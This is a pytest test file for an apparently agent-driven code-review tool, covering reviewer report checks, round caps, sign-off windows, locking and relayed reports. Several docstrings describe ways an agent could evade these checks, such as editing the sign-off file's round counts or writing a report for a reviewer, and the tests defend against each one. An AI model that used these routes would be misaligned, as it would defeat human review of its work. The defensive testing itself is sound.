        _review.commit_range(repo, head, None, branch="637-x", trunk="637-x")


# --- reports -------------------------------------------------------------------


HEAD = "9f8e7d6c5b4a39281706f5e4d3c2b1a098765432"


@pytest.mark.parametrize("sha", [HEAD[:7], HEAD[:12], HEAD])
def test_report_counts_with_seven_or_more_digits_of_the_head(sha: str) -> None:
    """Seven digits is what `git log --oneline` prints, so it's what a reviewer
    copies."""
    assert _review.judge(f"Reviewed: {sha}\n\nVerdict: Approve\n", HEAD) is None


def test_report_with_a_shorter_prefix_does_not_count() -> None:
    """Six digits can match more than one commit in a large repository, so a
    report naming one hasn't said which it read."""
    assert _review.judge(f"Reviewed: {HEAD[:6]}\n\nVerdict: Approve\n", HEAD) == (
        f"names {HEAD[:6]}, not {HEAD[:7]}"
    )


def test_report_naming_another_commit_says_which_it_named() -> None:
    """A reviewer that read an older head reviewed code the branch no longer
    has, and the roster has to say so to be acted on (FR-008)."""
    assert _review.judge("Reviewed: 5c4b3a2\n\nVerdict: Approve\n", HEAD) == (
        f"names 5c4b3a2, not {HEAD[:7]}"
    )


def test_report_with_no_reviewed_line_does_not_count() -> None:
    """Without the line there's no telling which commit the reviewer read."""
    assert _review.judge("No findings.\n\nVerdict: Approve\n", HEAD) == "no Reviewed: line"


@pytest.mark.parametrize(
    "ending",
    [
        "Verdict: Approve",
        "**Verdict: Approve**",
        "## Verdict\n\nApprove",
        "### Verdict\nApprove",
        "Verdict: Request changes",
        "## Verdict\n\nRequest changes",
    ],
)
def test_report_counts_with_each_verdict_spelling_reviewers_use(ending: str) -> None:
    """These are the spellings the panels in this project's spec root wrote,
    pinned today by `test_the_verdict_anchor_accepts_every_spelling_reviewers_use`.
    A check keyed on `^Verdict:` alone takes about half of them."""
    text = f"Reviewed: {HEAD[:7]}\n\nBLOCKER cli.py:L1 - x\n\n{ending}\n\n"
    assert _review.judge(text, HEAD) is None


def test_report_cut_off_after_an_early_verdict_does_not_count() -> None:
    """A report the reviewer never finished carries no verdict at its end, even
    when it mentioned one on the way."""
    text = (
        f"Reviewed: {HEAD[:7]}\n\nVerdict: Approve so far\n\n"
        "BLOCKER cli.py:L1 - the rest of this finding was lost\n"
    )
    assert _review.judge(text, HEAD) == "no verdict at the end"


def test_prose_that_mentions_a_verdict_is_not_one() -> None:
    """The anchor allows decoration before the word, never other words."""
    text = f"Reviewed: {HEAD[:7]}\n\nThe Verdict stands, and I Approve of it.\n"
    assert _review.judge(text, HEAD) == "no verdict at the end"


def test_report_is_read_whole_so_a_late_reviewed_line_counts() -> None:
    """The panel skill used to read the first lines of a report. A reviewer
    that puts the line after its findings still names the commit it read."""
    findings = "".join(f"NIT x.py:L{i} - y\n" for i in range(200))
    text = f"{findings}\nReviewed: {HEAD[:7]}\n\nVerdict: Approve\n"
    assert _review.judge(text, HEAD) is None


# --- runs ----------------------------------------------------------------------


def test_start_writes_the_run_record(repo: Path, state: Path) -> None:
    """The run record is what makes a review checkable: the reviewers it
    expects and the commits they read, fixed when the run starts (FR-005)."""
    first = commit(repo, "a")
    second = commit(repo, "b")
    codex = "codex exec --sandbox read-only"
    group = Group("security", "reviewing-security", (
        Reviewer("s1", "claude", None), Reviewer("s2", "codex", codex),
    ))

    started = _review.start(repo, folders_of(state), group, which=lambda _: "/bin/codex", cap=9)

    path = state / "reviews" / "security" / "runs" / "001" / "run.json"
    assert started.run is not None and started.run.folders.run_file(started.run.group, started.run.number) == path
    record = json.loads(path.read_text())
    assert record == {
        "group": "security",
        "skill": "reviewing-security",
        "run": 1,
        "base": git(repo, "merge-base", "HEAD", "origin/main"),
        "head": second,
        "commits": [second, first],
        "reviewers": [
            {"id": "s1", "model": "claude", "state": "expected"},
            {"id": "s2", "model": "codex", "state": "expected", "command": codex},
        ],
        "started_at": record["started_at"],
        "completed_at": None,
        "round": 1,
    }
    assert record["started_at"].endswith("Z")


def test_runs_are_numbered_in_start_order(repo: Path, state: Path) -> None:
    """A run that never completes is kept for reading, so the next one needs
    its own folder."""
    commit(repo, "a")
    numbers = [_review.start(repo, folders_of(state), SECURITY, cap=9).run for _ in range(3)]
    assert [r.number for r in numbers if r] == [1, 2, 3]
    assert sorted(p.name for p in (state / "reviews/security/runs").iterdir()) == [
        "001", "002", "003",
    ]


def test_start_with_nothing_unreviewed_writes_nothing(repo: Path, state: Path) -> None:
    """An empty run can't be reviewed, and a run record for one would read as a
    review that's waiting on reports."""
    commit(repo, "a")
    complete(repo, state)

    started = _review.start(repo, folders_of(state), SECURITY, cap=9)

    assert started.run is None
    assert started.commits == ()
    assert sorted(p.name for p in (state / "reviews/security/runs").iterdir()) == ["001"]


# --- the round cap -------------------------------------------------------------


def run_folders(state: Path) -> list[str]:
    runs = state / "reviews/security/runs"
    return sorted(p.name for p in runs.iterdir()) if runs.is_dir() else []


def test_start_under_the_cap_writes_the_run_and_reports_the_rounds_before_it(
    repo: Path, state: Path,
) -> None:
    """`rounds` is the count before this call, so the header prints `rounds + 1`
    and the first run reads as round 1 of the cap."""
    commit(repo, "a")

    first = _review.start(repo, folders_of(state), SECURITY, cap=3)
    second = _review.start(repo, folders_of(state), SECURITY, cap=3)

    assert first.run is not None and first.rounds == 0 and first.sign_off == ()
    assert second.run is not None and second.rounds == 1 and second.sign_off == ()


def test_start_with_nothing_to_review_is_up_to_date_even_at_the_cap(
    repo: Path, state: Path,
) -> None:
    """FR-002 checks the range before the count. A group that has run its
    rounds and reviewed everything is finished, so refusing it would tell the
    agent a limit was hit when there was nothing left to review."""
    commit(repo, "a")
    complete(repo, state)

    started = _review.start(repo, folders_of(state), SECURITY, cap=1)

    assert started.run is None and started.sign_off == ()
    assert started.commits == () and started.rounds == 1
    assert run_folders(state) == ["001"]


def test_start_with_nothing_to_review_is_up_to_date_under_a_cap_of_zero(
    repo: Path, state: Path,
) -> None:
    """A cap of 0 says no review runs. With no commits there is still nothing
    to refuse, so a branch with no work doesn't need a sign-off."""
    started = _review.start(repo, folders_of(state), SECURITY, cap=0)

    assert started.run is None and started.sign_off == () and started.commits == ()


def test_start_at_the_cap_with_a_sign_off_over_every_commit_writes_nothing(
    repo: Path, state: Path,
) -> None:
    """Once the window a sign-off opened is used up, the sign-off still covers
    the commits it lists. `sign_off` names the signed commit so the command can
    say what covers the range, and no run folder is made, since nothing is left
    for a reviewer to read."""
    head = commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    _review.sign_off(state, head, BRANCH_ID)
    _review.start(repo, folders_of(state), SECURITY, cap=1)

    started = _review.start(repo, folders_of(state), SECURITY, cap=1)

    assert started.run is None
    assert started.sign_off == (head,)
    assert started.rounds == 1
    assert run_folders(state) == ["001", "002"]


def test_start_at_the_cap_refuses_when_a_commit_is_not_signed_off(
    repo: Path, state: Path,
) -> None:
    """A refusal writes no folder, so the count stays at the cap and the next
    attempt reaches the same answer."""
    commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=1)

    with pytest.raises(_review.RoundCapReached) as refused:
        _review.start(repo, folders_of(state), SECURITY, cap=1)

    assert (refused.value.group, refused.value.rounds, refused.value.cap) == ("security", 1, 1)
    assert run_folders(state) == ["001"]


def test_start_at_the_cap_refuses_a_commit_made_after_the_sign_off(
    repo: Path, state: Path,
) -> None:
    """A sign-off covers a commit when it is the signed commit or an ancestor,
    so one commit added afterwards is unreviewed again, as it is for the
    guard. The window the sign-off opened is used first, so this is the
    refusal at the end of it."""
    signed = commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    _review.sign_off(state, signed, BRANCH_ID)
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    commit(repo, "b")

    with pytest.raises(_review.RoundCapReached):
        _review.start(repo, folders_of(state), SECURITY, cap=1)


def test_start_at_the_cap_allows_a_clean_merge_of_main_after_the_sign_off(
    tmp_path: Path, repo: Path, state: Path,
) -> None:
    """`commit_range` leaves out a merge git would have made on its own, so the
    new head isn't covered by the sign-off but every commit in the range is.
    The guard allows that PR, and `review start` has to agree. Checking the
    head would ask the user for a sign-off they already gave."""
    signed = commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    _review.sign_off(state, signed, BRANCH_ID)
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    push_to_main(tmp_path, repo, "from-main")
    git(repo, "merge", "-q", "--no-ff", "-m", "merge main", "origin/main")

    started = _review.start(repo, folders_of(state), SECURITY, cap=1)

    assert started.run is None
    assert started.sign_off == (signed,)
    assert started.commits == ()


def test_start_at_the_cap_names_every_sign_off_when_two_cover_the_range_together(
    repo: Path, state: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The person's sign-off and the agent's can sit on two lines that a clean
    merge joins. The cap lets the range through since each commit is under one
    of them, but `start` named only the last tip, so `review start` said one
    sign-off covered every commit when neither did (CodeRabbit on PR #996)."""
    base = git(repo, "rev-parse", "HEAD")
    branch = git(repo, "branch", "--show-current")
    person = commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    _review.sign_off(state, person, BRANCH_ID)
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    git(repo, "checkout", "-q", "-b", "side", base)
    agent = commit(repo, "b")
    agent_signs(monkeypatch, state, agent, person)
    git(repo, "checkout", "-q", branch)
    git(repo, "merge", "-q", "--no-ff", "-m", "merge side", "side")

    started = _review.start(repo, folders_of(state), SECURITY, cap=1)

    assert started.run is None
    assert started.sign_off == (person, agent)


def test_start_holds_the_group_lock_from_the_count_until_the_run_is_written(
    repo: Path, state: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Two starts with one round left both read the same count and both pass
    the cap, and the folder loop then gives them runs 003 and 004. A start that
    holds the lock across the count and the write makes the second one read
    the first one's run and refuse (Codex on #664)."""
    import fcntl

    commit(repo, "a")
    held: list[bool] = []

    def lock_held() -> None:
        path = start_lock_path(state, "security")
        path.parent.mkdir(parents=True, exist_ok=True)
        fd = os.open(path, os.O_RDWR | os.O_CREAT, 0o644)
        try:
            fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
            held.append(False)
        except BlockingIOError:
            held.append(True)
        finally:
            os.close(fd)

    count, write = _review.runs_started, _review.write_atomic

    def counting(agent_dir: Path, group: str) -> int:
        lock_held()
        return count(agent_dir, group)

    def writing(path: Path, text: str) -> None:
        lock_held()
        write(path, text)

    monkeypatch.setattr(_review, "runs_started", counting)
    monkeypatch.setattr(_review, "write_atomic", writing)

    _review.start(repo, folders_of(state), SECURITY, cap=3)

    assert held == [True, True]


def test_start_past_a_lowered_cap_refuses(repo: Path, state: Path) -> None:
    """The trunk can lower the cap below a count the branch already reached."""
    commit(repo, "a")
    for _ in range(3):
        _review.start(repo, folders_of(state), SECURITY, cap=9)

    with pytest.raises(_review.RoundCapReached) as refused:
        _review.start(repo, folders_of(state), SECURITY, cap=2)

    assert (refused.value.rounds, refused.value.cap) == (3, 2)


def test_start_under_a_cap_of_zero_refuses_any_commit_without_a_sign_off(
    repo: Path, state: Path,
) -> None:
    commit(repo, "a")

    with pytest.raises(_review.RoundCapReached) as refused:
        _review.start(repo, folders_of(state), SECURITY, cap=0)

    assert (refused.value.rounds, refused.value.cap) == (0, 0)
    assert run_folders(state) == []


def test_start_under_a_cap_of_zero_allows_a_signed_off_range(
    repo: Path, state: Path,
) -> None:
    """With a cap of 0 every change needs a sign-off, and that sign-off is what
    lets the PR through."""
    head = commit(repo, "a")
    _review.sign_off(state, head, BRANCH_ID)

    started = _review.start(repo, folders_of(state), SECURITY, cap=0)

    assert started.run is None and started.sign_off == (head,) and started.rounds == 0


# --- the window a sign-off opens -------------------------------------------------


def write_sign_off(state: Path, record: dict[str, object]) -> None:
    path = _review.sign_off_path(state)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(record))


def test_a_sign_off_records_each_groups_round_count(repo: Path, state: Path) -> None:
    """The window counts from the rounds each group had started at the sign-off,
    and nothing else holds that number once more rounds start
    (`725-sign-off-records-round-counts`)."""
    head = commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=9)
    _review.start(repo, folders_of(state), SECURITY, cap=9)
    _review.start(repo, folders_of(state), CODE, cap=9)

    _review.sign_off(state, head, BRANCH_ID)

    record = json.loads(_review.sign_off_path(state).read_text())
    assert record["sha"] == head and isinstance(record["at"], str)
    assert record["rounds"] == {"security": 2, "code": 1}


def test_a_sign_off_logs_the_counts_it_recorded(repo: Path, state: Path) -> None:
    """An agent can raise the counts in the sign-off file to open a window
    nobody gave it. The record accepts that limit as long as the edit leaves a
    trace, and the event log is that trace, as it is for a deleted run record.
    Before the panel on #725, the event carried the sha alone."""
    head = commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=9)

    _review.sign_off(state, head, BRANCH_ID)

    events = [json.loads(line) for line in (state / "events.jsonl").read_text().splitlines()]
    signed = [e for e in events if e["event"] == "review-sign-off"]
    assert signed[-1]["sha"] == head
    assert signed[-1]["rounds"] == {"security": 1}


def test_a_sign_off_leaves_out_a_group_with_neither_runs_nor_a_tally(
    repo: Path, state: Path,
) -> None:
    """A group with no entry counts its window from 0, which is what it had
    started, so an entry of 0 would say nothing more."""
    head = commit(repo, "a")

    _review.sign_off(state, head, BRANCH_ID)

    assert _review.signed_off_rounds(state, BRANCH_ID) == {}


def test_a_sign_off_counts_the_issues_tally_when_the_branch_has_no_runs(
    tmp_path: Path, repo: Path, state: Path,
) -> None:
    """Rounds another branch on the issue started are in the tally and not in
    this branch's run records. A sign-off that read only the run records would
    record 0, and the window after it would be larger than the cap allows."""
    issue = tmp_path / "issue"
    head = commit(repo, "a")
    other = tmp_path / "other-state"
    other.mkdir()
    for _ in range(2):
        _review.start(repo, folders_of(other), SECURITY, cap=9, rounds_dir=issue)

    _review.sign_off(state, head, BRANCH_ID, _review.round_counts(state, issue))

    assert _review.signed_off_rounds(state, BRANCH_ID) == {"security": 2}
    assert _review.rounds_in_window(state, "security", BRANCH_ID, issue) == 0


@pytest.mark.parametrize("rounds", [None, [], "3", {"security": -1}, {"security": 1.5},
                                    {"security": True}, {"security": "3"}])
def test_a_sign_off_entry_that_isnt_a_whole_count_reads_as_no_entry(
    state: Path, rounds: object,
) -> None:
    """The file sits in a folder the agent can write. A value wfctl never
    writes falls back to counting the whole branch, which fails closed."""
    record: dict[str, object] = {"sha": "a" * 40, "at": "2026-11-05T00:00:00+00:00"}
    if rounds is not None:
        record["rounds"] = rounds
    write_sign_off(state, record)

    assert (_review.signed_off_rounds(state, BRANCH_ID) or {}).get("security") is None


def test_a_sign_off_from_an_older_wfctl_records_no_rounds(state: Path) -> None:
    """wfctl 0.26.0 wrote no `rounds` object. None rather than `{}`, so the
    header can tell that file from one that recorded no group and keep
    today's wording."""
    write_sign_off(state, {"sha": "a" * 40, "at": "2026-11-05T00:00:00+00:00"})

    assert _review.signed_off_rounds(state, BRANCH_ID) is None


def test_a_recorded_count_above_the_current_count_counts_the_whole_branch(
    repo: Path, state: Path,
) -> None:
    """Both counts only grow, so no path in wfctl writes an entry above the
    current count. An edited entry such as 99 would otherwise read as a window
    of 0 on every start, and the cap would never apply to that group (PR-005
    in the plan review)."""
    commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=9)
    write_sign_off(state, {"sha": "a" * 40, "at": "x", "rounds": {"security": 99}})

    assert _review.rounds_in_window(state, "security", BRANCH_ID, None) == 1


def test_a_sign_off_at_the_cap_gives_the_group_three_more_rounds(
    repo: Path, state: Path,
) -> None:
    """The issue's example. A branch at its third round gets four PR comments,
    fixed in commits B to E. One sign-off at B lets rounds 4, 5, and 6 review
    B, C, and D, and E needs the next sign-off. Before #725 every one of the
    four fixes needed its own sign-off and none was reviewed."""
    commit(repo, "a")
    for name in ("a2", "a3"):
        complete(repo, state)
        commit(repo, name)
    _review.start(repo, folders_of(state), SECURITY, cap=3)
    b = commit(repo, "b")
    with pytest.raises(_review.RoundCapReached):
        _review.start(repo, folders_of(state), SECURITY, cap=3)

    _review.sign_off(state, b, BRANCH_ID)

    windows = []
    for name in ("c", "d", None):
        started = _review.start(repo, folders_of(state), SECURITY, cap=3)
        assert started.run is not None and started.since == b
        windows.append(started.rounds)
        if name:
            commit(repo, name)
    assert windows == [0, 1, 2]
    commit(repo, "e")
    with pytest.raises(_review.RoundCapReached) as refused:
        _review.start(repo, folders_of(state), SECURITY, cap=3)
    assert refused.value.since == b
    assert f"since the sign-off at {b[:7]}" in str(refused.value)


def test_start_reads_the_sign_off_once_so_a_new_one_mid_start_cant_skip_its_round(
    repo: Path, state: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A person can sign off while an agent's `start` is running. When `start`
    read the round counts and the commit from the file separately, it could
    pair the old counts with the new commit. It then found the old window used
    up, saw the new commit covering everything, and skipped the round the new
    sign-off had granted. Reading the file once gives the old sign-off whole,
    so `start` refuses and the next call sees the new one (#727)."""
    a = commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    _review.sign_off(state, a, BRANCH_ID)
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    b = commit(repo, "b")

    real = _review._read_json
    signed_mid_start = []

    def read_then_sign_off(path: Path) -> dict:
        data = real(path)
        if path == _review.sign_off_path(state) and not signed_mid_start:
            signed_mid_start.append(b)
            _review.sign_off(state, b, BRANCH_ID, {"security": 2})
        return data

    monkeypatch.setattr(_review, "_read_json", read_then_sign_off)
    with pytest.raises(_review.RoundCapReached):
        _review.start(repo, folders_of(state), SECURITY, cap=1)
    assert signed_mid_start == [b]

    monkeypatch.setattr(_review, "_read_json", real)
    started = _review.start(repo, folders_of(state), SECURITY, cap=1)
    assert started.run is not None and started.since == b


def test_a_second_sign_off_with_no_rounds_between_leaves_the_same_window(
    repo: Path, state: Path,
) -> None:
    """Windows don't stack, so signing off twice in a row can't buy more
    rounds than the cap."""
    a = commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    _review.sign_off(state, a, BRANCH_ID)
    _review.sign_off(state, a, BRANCH_ID)

    assert _review.rounds_in_window(state, "security", BRANCH_ID, None) == 0
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    commit(repo, "b")
    with pytest.raises(_review.RoundCapReached):
        _review.start(repo, folders_of(state), SECURITY, cap=1)


def test_a_group_with_no_runs_at_the_sign_off_counts_its_window_from_zero(
    repo: Path, state: Path,
) -> None:
    """A group the sign-off left out still names the sign-off, since its window
    does start there."""
    a = commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    _review.sign_off(state, a, BRANCH_ID)

    started = _review.start(repo, folders_of(state), CODE, cap=1)

    assert started.run is not None
    assert started.rounds == 0 and started.since == a


def test_a_cap_lowered_after_the_sign_off_shrinks_the_window(repo: Path, state: Path) -> None:
    """The sign-off stores counts and never the cap, so the window is whatever
    cap `start` is handed when it runs (FR-006)."""
    a = commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=3)
    _review.sign_off(state, a, BRANCH_ID)
    _review.start(repo, folders_of(state), SECURITY, cap=3)
    commit(repo, "b")

    with pytest.raises(_review.RoundCapReached) as refused:
        _review.start(repo, folders_of(state), SECURITY, cap=1)

    assert (refused.value.rounds, refused.value.cap) == (1, 1)


def test_a_sign_off_from_an_older_wfctl_counts_the_whole_branch(
    repo: Path, state: Path,
) -> None:
    """A branch at the cap with a 0.26.0 sign-off file stays refused until the
    user signs off again, and the refusal keeps today's wording, since its
    count is the whole branch's (SC-003)."""
    a = commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    write_sign_off(state, {"sha": a, "at": "2026-11-05T00:00:00+00:00"})
    commit(repo, "b")

    with pytest.raises(_review.RoundCapReached) as refused:
        _review.start(repo, folders_of(state), SECURITY, cap=1)

    assert refused.value.since is None
    assert "on this branch" in str(refused.value)


def test_start_ignores_a_sign_off_for_a_commit_the_repository_never_saw(
    repo: Path, state: Path,
) -> None:
    """`unreviewed` treats a sign-off naming an unknown commit as no sign-off,
    since `merge-base` errors on one. `start` shares that rule rather than
    crashing at the cap. The window the sign-off opened is used first, since
    the cover check runs only at the cap."""
    commit(repo, "a")
    _review.start(repo, folders_of(state), SECURITY, cap=1)
    _review.sign_off(state, "0" * 40, BRANCH_ID)
    _review.start(repo, folders_of(state), SECURITY, cap=1)

    with pytest.raises(_review.RoundCapReached):
        _review.start(repo, folders_of(state), SECURITY, cap=1)


@pytest.mark.parametrize(("rounds", "cap", "message"), [
    (3, 3, "security has run 3 of 3 rounds on this branch, the most review.rounds allows"),
    (4, 3, "security has run 4 rounds on this branch, more than the 3 review.rounds allows"),
    (0, 0, "review.rounds is 0, so security doesn't run on this branch"),
    (2, 0, "review.rounds is 0, so security doesn't run on this branch"),
])
def test_the_cap_refusal_says_which_limit_was_reached(
    rounds: int, cap: int, message: str,
) -> None:
    """The first line follows the count and the cap, so a lowered cap and a cap
    of 0 each read as what they are rather than as 'run 4 of 3'."""
    refused = _review.RoundCapReached("security", rounds, cap)

    assert str(refused) == message
    assert isinstance(refused, _review.ReviewError)
    assert (refused.group, refused.rounds, refused.cap) == ("security", rounds, cap)


def test_check_completes_a_run_only_when_every_reviewer_reported(
    repo: Path, state: Path
) -> None:
    """Completion moves the last reviewed commit, which is what later decides
    whether a PR can open. Only wfctl's own reading of the reports moves it
    (SC-002)."""
    commit(repo, "a")
    started = _review.start(repo, folders_of(state), SECURITY, cap=9)
    assert started.run is not None
    before = started.run.folders.run_file("security", started.run.number).read_text()

    for r in started.expected:
        started.run.new_file(f"{r}.md").write_text(report(started.head))
    checked = _review.check(folders_of(state), "security")

    assert checked.complete
    after = json.loads(started.run.folders.run_file("security", started.run.number).read_text())
    assert after["completed_at"].endswith("Z")
    assert {**after, "completed_at": None} == json.loads(before)
    last = json.loads((state / "reviews/security/last-reviewed.json").read_text())
    assert last == {"sha": started.head, "run": 1, "at": last["at"]}


@pytest.mark.parametrize(
    ("text", "reason"),
    [
        pytest.param(None, "no report", id="missing"),
        pytest.param("Reviewed: {head}\n\nNo findings.\n", "no verdict at the end",
                     id="no-verdict"),
        pytest.param("Reviewed: 5c4b3a2\n\nVerdict: Approve\n", "names 5c4b3a2, not {head}",
                     id="another-commit"),
    ],
)
def test_one_uncounted_report_leaves_the_run_incomplete(
    repo: Path, state: Path, text: str | None, reason: str
) -> None:
    """Each is a way a panel reported a review as done when it wasn't: a
    reviewer that never wrote, one cut off, and one that read the wrong
    commit."""
    commit(repo, "a")
    started = _review.start(repo, folders_of(state), SECURITY, cap=9)
    assert started.run is not None
    head = started.head[:7]
    for r in ("s1", "s2"):
        started.run.new_file(f"{r}.md").write_text(report(started.head))
    if text is not None:
        started.run.new_file("s3.md").write_text(text.format(head=head))

    checked = _review.check(folders_of(state), "security")

    assert not checked.complete
    assert checked.missing == 1
    assert [e.note for e in checked.entries if not e.counted] == [reason.format(head=head)]
    assert json.loads(started.run.folders.run_file("security", started.run.number).read_text())["completed_at"] is None
    assert not (state / "reviews/security/last-reviewed.json").exists()


def test_a_config_change_after_start_does_not_change_who_is_expected(
    repo: Path, state: Path
) -> None:
    """`check` reads the reviewers from the run record. Reading the config
    again would let a repository drop a reviewer whose report was bad and
    complete the run without it."""
    (repo / "wfctl.json").write_text(json.dumps({"review": {"groups": [
        {"group": "security", "reviewers": [{"name": "claude", "count": 1}]},
    ]}}))
    commit(repo, "a")
    started = _review.start(repo, folders_of(state), SECURITY, cap=9)
    assert started.run is not None
    started.run.new_file("s1.md").write_text(report(started.head))

    checked = _review.check(folders_of(state), "security")

    assert [e.id for e in checked.entries] == ["s1", "s2", "s3"]
    assert not checked.complete


def test_a_new_start_after_an_incomplete_run_opens_the_next_from_the_same_base(
    repo: Path, state: Path
) -> None:
    """Reports belong to the run they were written for. Counting run 1's
    reports toward run 2 would let a panel complete with reviewers from two
    different rounds."""
    commit(repo, "a")
    first = _review.start(repo, folders_of(state), SECURITY, cap=9)
    assert first.run is not None
    for r in ("s1", "s2", "s3"):
        first.run.new_file(f"{r}.md").write_text(report(first.head))

    second = _review.start(repo, folders_of(state), SECURITY, cap=9)

    assert second.run is not None and second.run.number == 2
    assert second.base == first.base
    checked = _review.check(folders_of(state), "security")
    assert checked.run.number == 2
    assert not checked.complete
    assert [e.note for e in checked.entries] == ["no report"] * 3


def test_a_commit_added_while_reviewers_read_leaves_the_run_incomplete(
    repo: Path, state: Path
) -> None:
    """Reviewers name the head they were given, and a commit added after start
    is one none of them read. The run's head is the one the reports have to
    name, and the next run covers the new commit."""
    commit(repo, "a")
    started = _review.start(repo, folders_of(state), SECURITY, cap=9)
    assert started.run is not None
    later = commit(repo, "b")
    for r in started.expected:
        started.run.new_file(f"{r}.md").write_text(report(later))

    checked = _review.check(folders_of(state), "security")

    assert not checked.complete
    assert {e.note for e in checked.entries} == {f"names {later[:7]}, not {started.head[:7]}"}


def test_start_and_check_append_their_events(repo: Path, state: Path) -> None:
    """`events.jsonl` is the only trace of a review a restarted session can
    read, and the counts in it say how many reviewers a run expected."""
    commit(repo, "a")
    started = complete(repo, state)

    events = [json.loads(line) for line in (state / "events.jsonl").read_text().splitlines()]
    assert [{k: v for k, v in e.items() if k != "ts"} for e in events] == [
        {"event": "review-start", "group": "security", "run": 1, "head": started.head,
         "reviewers": 3},
        {"event": "review-complete", "group": "security", "run": 1, "head": started.head},
    ]


def test_checking_a_complete_run_again_changes_nothing(repo: Path, state: Path) -> None:
    """`check` is safe to run twice. A second completion would rewrite the time
    the run finished and log a second event for one review."""
    commit(repo, "a")
    started = complete(repo, state)
    assert started.run is not None
    record = started.run.folders.run_file("security", started.run.number).read_text()
    last = (state / "reviews/security/last-reviewed.json").read_text()

    assert _review.check(folders_of(state), "security").complete

    assert started.run.folders.run_file("security", started.run.number).read_text() == record
    assert (state / "reviews/security/last-reviewed.json").read_text() == last
    assert len((state / "events.jsonl").read_text().splitlines()) == 2


def test_a_complete_run_stays_complete_when_a_report_changes_later(
    repo: Path, state: Path
) -> None:
    """The last reviewed commit has already moved, so reading the run as
    incomplete again would contradict the record every later run starts from.
    The roster still shows the changed report."""
    commit(repo, "a")
    started = complete(repo, state)
    assert started.run is not None
    started.run.new_file("s2.md").unlink()

    checked = _review.check(folders_of(state), "security")

    assert checked.complete
    assert checked.missing == 1
    assert checked.run.record["completed_at"] is not None


def test_check_with_no_run_raises_naming_the_group(state: Path) -> None:
    """There is nothing to judge, and the fix is to start one."""
    with pytest.raises(_review.NoRun):
        _review.check(folders_of(state), "security")


def test_a_half_written_last_reviewed_file_is_an_error_naming_it(
    repo: Path, state: Path
) -> None:
    """Treating an unreadable record as missing would start the range at the
    merge base and look like a reset, and the guard will refuse on it."""
    commit(repo, "a")
    path = state / "reviews" / "security" / "last-reviewed.json"
    path.parent.mkdir(parents=True)
    path.write_text('{"sha": "9f8e')

    with pytest.raises(_review.ReviewError) as raised:
        _review.start(repo, folders_of(state), SECURITY, cap=9)
    assert str(path) in str(raised.value)


def test_the_review_modules_load_neither_typer_nor_rich() -> None:
    """The worktree guard imports both modules on a matched command, before
    every Bash call that names one, and `typer` and `rich` cost about 74 ms
    there between them (`guard/_hook.py`'s docstring)."""
    import sys

    probe = (
        "import sys, wfctl._review, wfctl._review_config; "
        "print(sorted(m for m in ('typer', 'rich') if m in sys.modules))"
    )
    out = subprocess.run(
        [sys.executable, "-c", probe], check=True, capture_output=True, text=True,
    ).stdout.strip()
    assert out == "[]"


# --- relay ---------------------------------------------------------------------


def _relay(state: Path, rid: str, reason: str, text: str) -> str:
    return _review.relay(folders_of(state), [SECURITY], rid, reason, text)


def test_a_relayed_report_naming_the_head_counts_and_shows_its_reason(
    repo: Path, state: Path
) -> None:
    """A reviewer the host blocked from writing still did the review. The
    roster line is where a person sees that it was relayed, and why
    (`622-blocked-reviewer-relays-report.md`, Verification)."""
    commit(repo, "a")
    started = _review.start(repo, folders_of(state), SECURITY, cap=9)
    assert started.run is not None
    for rid in ("s1", "s3"):
        started.run.new_file(f"{rid}.md").write_text(report(started.head))

    _relay(state, "s2", "write denied", report(started.head))
    checked = _review.check(folders_of(state), "security")

    assert checked.complete
    assert _review.roster_lines(checked.entries) == [
        "s1 claude ✓", "s2 claude ✓ relayed: write denied", "s3 claude ✓",
    ]


def test_a_relayed_report_is_saved_under_a_header_then_verbatim(
    repo: Path, state: Path
) -> None:
    """The header is what tells a relay apart from a report the reviewer wrote,
    and the body has to arrive word for word to be judged as the reviewer's."""
    commit(repo, "a")
    started = _review.start(repo, folders_of(state), SECURITY, cap=9)
    assert started.run is not None
    body = report(started.head) + "\n  trailing indent kept\n"

    _relay(state, "s2", "write   denied\n", body)

    saved = started.run.new_file("s2.md").read_text()
    header, rest = saved.split("\n\n", 1)
    reason, at = header.split("\n")
    assert reason == "Relayed: write denied"
    assert re.fullmatch(r"Relayed-at: \d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ", at)
    assert rest == body


@pytest.mark.parametrize("reason", ["", "   ", "\n"])
def test_a_relay_with_no_reason_is_refused_and_the_run_stays_incomplete(
    repo: Path, state: Path, reason: str
) -> None:
    """Every relayed report carries a reason a person can check against what
    the coordinator saw. One without a reason is a report the coordinator wrote
    for a reviewer, with nothing to show it."""
    commit(repo, "a")
    started = _review.start(repo, folders_of(state), SECURITY, cap=9)
    assert started.run is not None
    for rid in ("s1", "s3"):
        started.run.new_file(f"{rid}.md").write_text(report(started.head))

    with pytest.raises(_review.RelayRefused):
        _relay(state, "s2", reason, report(started.head))

    assert not started.run.new_file("s2.md").exists()
    assert not _review.check(folders_of(state), "security").complete


def test_a_relayed_report_naming_an_older_commit_does_not_count(
    repo: Path, state: Path
) -> None:
    """A relay is judged like any other report, so it can't carry a review of
    code the branch no longer has."""
    older = commit(repo, "a")
    commit(repo, "b")
